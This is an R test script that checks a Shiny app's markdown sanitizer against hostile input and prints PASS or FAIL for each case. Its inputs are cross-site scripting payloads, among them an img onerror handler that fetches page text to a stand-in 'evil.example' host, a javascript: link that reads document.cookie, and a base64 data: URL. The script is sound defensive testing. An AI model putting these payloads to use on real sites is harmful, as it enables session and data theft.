# Checks safe_markdown() from app.R against hostile markdown, with the real
# shiny/commonmark this machine has. Run from the repo directory:
#     Rscript tests/check_safe_markdown.R
# Prints PASS/FAIL per case and exits non-zero on any failure. No notebook data.
suppressPackageStartupMessages(library(shiny))

src <- readLines("app.R", warn = FALSE)
start <- grep("^safe_markdown <- function", src)
stopifnot(length(start) == 1)
end <- start + which(src[start:length(src)] == "}")[1] - 1
eval(parse(text = src[start:end]))

failures <- 0
check <- function(name, ok) {
  cat(if (isTRUE(ok)) "PASS " else "FAIL ", name, "\n", sep = "")
  if (!isTRUE(ok)) failures <<- failures + 1
}
out <- function(md) as.character(safe_markdown(md))

h <- out('Known already? <img src=x onerror="fetch(\'https://evil.example/?\'+document.body.innerText)">')
check("raw <img onerror> becomes harmless text", !grepl("<img", h) && grepl("&lt;img", h))

h <- out("<script>alert(1)</script> and <iframe src='https://evil.example'></iframe>")
check("raw <script> and <iframe> never become tags", !grepl("<script|<iframe", h, ignore.case = TRUE))

h <- out("<svg onload=alert(1)><a href=javascript:alert(1)>x</a></svg>")
check("raw <svg onload> and inline <a> never become tags", !grepl("<svg|<a href=javascript", h, ignore.case = TRUE))

h <- out("![chart](https://tracker.example/pixel.png)")
check("a markdown image becomes a link, so nothing loads by itself",
      !grepl("<img", h) && grepl('href="https://tracker.example/pixel.png"', h, fixed = TRUE))

h <- out("[click](javascript:alert(document.cookie))")
check("a javascript: link goes nowhere", !grepl("javascript:", h, ignore.case = TRUE) && grepl('href="#"', h, fixed = TRUE))

h <- out("[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)")
check("a data: link goes nowhere", !grepl("data:text", h, ignore.case = TRUE))

h <- out("See [Smith 2024](https://doi.org/10.1000/xyz) and [mail](mailto:a@b.org).")
check("ordinary citation links survive",
      grepl('href="https://doi.org/10.1000/xyz"', h, fixed = TRUE) && grepl("mailto:a@b.org", h, fixed = TRUE))
check("links open in a new tab and send no referrer",
      grepl("target='_blank' rel='noopener noreferrer'", h, fixed = TRUE))

h <- out("**Known already?** Partly.\n\n- point one\n- p < 0.05 holds")
check("ordinary markdown still renders", grepl("<strong>Known already?</strong>", h, fixed = TRUE) && grepl("<li>", h, fixed = TRUE))
check("a literal less-than shows as text", grepl("p &lt; 0.05", h, fixed = TRUE))

check("empty and missing input are fine",
      identical(out(NA), "") && identical(out(NULL), "") && identical(out(character(0)), ""))

if (failures > 0) { cat(failures, "check(s) failed\n"); quit(status = 1) }
cat("all safe_markdown checks passed\n")
